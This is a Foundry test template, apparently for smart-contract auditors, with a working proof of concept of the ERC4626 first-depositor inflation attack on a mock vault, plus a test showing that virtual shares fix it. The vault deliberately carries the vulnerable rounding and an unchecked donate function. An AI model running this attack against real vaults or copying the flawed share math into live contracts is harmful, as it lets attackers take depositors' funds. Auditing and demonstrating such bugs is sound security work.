// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// TEMPLATE: ERC4626 first-depositor inflation attack PoC.
// Copy this, replace MockVault with the target's exact conversion logic
// (copy the vulnerable function bodies verbatim, note source line numbers),
// and adjust the asset/decimals. Include BOTH the attack test and the fix test.
//
// IMPORTANT: address literals must be valid hex. Use address(uint160(0x...))
// for readable labels — words like 0xATTACKER won't compile.

contract MockERC20 {
    string public name;
    uint8 public decimals;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory _name, uint8 _dec) { name = _name; decimals = _dec; }
    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transfer(address to, uint256 a) external returns (bool) {
        require(balanceOf[msg.sender] >= a); balanceOf[msg.sender] -= a;
        unchecked { balanceOf[to] += a; } return true;
    }
    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        require(balanceOf[f] >= a && allowance[f][msg.sender] >= a);
        allowance[f][msg.sender] -= a; balanceOf[f] -= a;
        unchecked { balanceOf[to] += a; } return true;
    }
}

// Minimal vault replicating the vulnerable share math. VAS = virtual shares.
// Deploy with VAS=0 to show the bug, VAS=1e18 to show the fix.
contract MockVault {
    MockERC20 public asset;
    uint256 public totalSupply;
    uint256 public _totalAssets;
    uint256 public immutable VAS;
    mapping(address => uint256) public balanceOf;

    constructor(MockERC20 _a, uint256 _vas) { asset = _a; VAS = _vas; }
    function totalAssets() public view returns (uint256) { return _totalAssets; }

    function convertToShares(uint256 assets) public view returns (uint256) {
        uint256 s = totalSupply;
        return s == 0 ? assets : assets * (s + VAS) / (totalAssets() + VAS);
    }
    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 s = totalSupply;
        return s == 0 ? shares : shares * (totalAssets() + VAS) / (s + VAS);
    }
    function deposit(uint256 assets, address recv) external returns (uint256 shares) {
        shares = convertToShares(assets);
        require(shares > 0, "ZERO_SHARES");
        asset.transferFrom(msg.sender, address(this), assets);
        _totalAssets += assets; totalSupply += shares; balanceOf[recv] += shares;
    }
    // The vulnerable permissionless donation (no threshold check).
    function donate(uint256 assets) external {
        require(assets > 0);
        asset.transferFrom(msg.sender, address(this), assets);
        _totalAssets += assets;
    }
    function redeem(uint256 shares, address recv) external returns (uint256 assets) {
        require(balanceOf[msg.sender] >= shares);
        assets = convertToAssets(shares);
        balanceOf[msg.sender] -= shares; totalSupply -= shares;
        _totalAssets -= assets; asset.transfer(recv, assets);
    }
}

contract InflationPoC is Test {
    MockERC20 token;
    MockVault vaultVuln;  // VAS = 0
    MockVault vaultSafe;  // VAS = 1e18
    address attacker = address(uint160(0xA11CE));
    address victim   = address(uint160(0xB0B));

    function setUp() public {
        token = new MockERC20("Token", 18);
        vaultVuln = new MockVault(token, 0);
        vaultSafe = new MockVault(token, 1e18);
        token.mint(attacker, 200 ether);
        token.mint(victim, 100 ether);
        vm.prank(attacker); token.approve(address(vaultVuln), type(uint256).max);
        vm.prank(attacker); token.approve(address(vaultSafe), type(uint256).max);
        vm.prank(victim);   token.approve(address(vaultVuln), type(uint256).max);
        vm.prank(victim);   token.approve(address(vaultSafe), type(uint256).max);
    }

    // ATTACK succeeds with VAS = 0: victim gets 0 shares.
    function test_attack_VAS0() public {
        vm.prank(attacker); vaultVuln.deposit(1, attacker);   // 1 share
        vm.prank(attacker); vaultVuln.donate(100 ether);      // inflate
        assertEq(vaultVuln.convertToShares(10 ether), 0, "victim rounds to 0 shares");
        vm.prank(victim);
        vm.expectRevert("ZERO_SHARES");
        vaultVuln.deposit(10 ether, victim);
    }

    // FIX works with VAS = 1e18: victim gets non-zero shares, attacker can't steal.
    function test_fix_VAS1e18() public {
        vm.prank(attacker); vaultSafe.deposit(1, attacker);
        vm.prank(attacker); vaultSafe.donate(100 ether);
        uint256 victimShares = vaultSafe.convertToShares(10 ether);
        assertTrue(victimShares > 0, "victim gets shares with VAS");
        vm.prank(victim); uint256 got = vaultSafe.deposit(10 ether, victim);
        assertTrue(got > 0);
        vm.prank(attacker);
        uint256 redeemed = vaultSafe.redeem(1, attacker);
        // attacker does not profit from victim's deposit
        assertTrue(redeemed <= 100 ether + 1e15, "attacker gain bounded");
    }
}
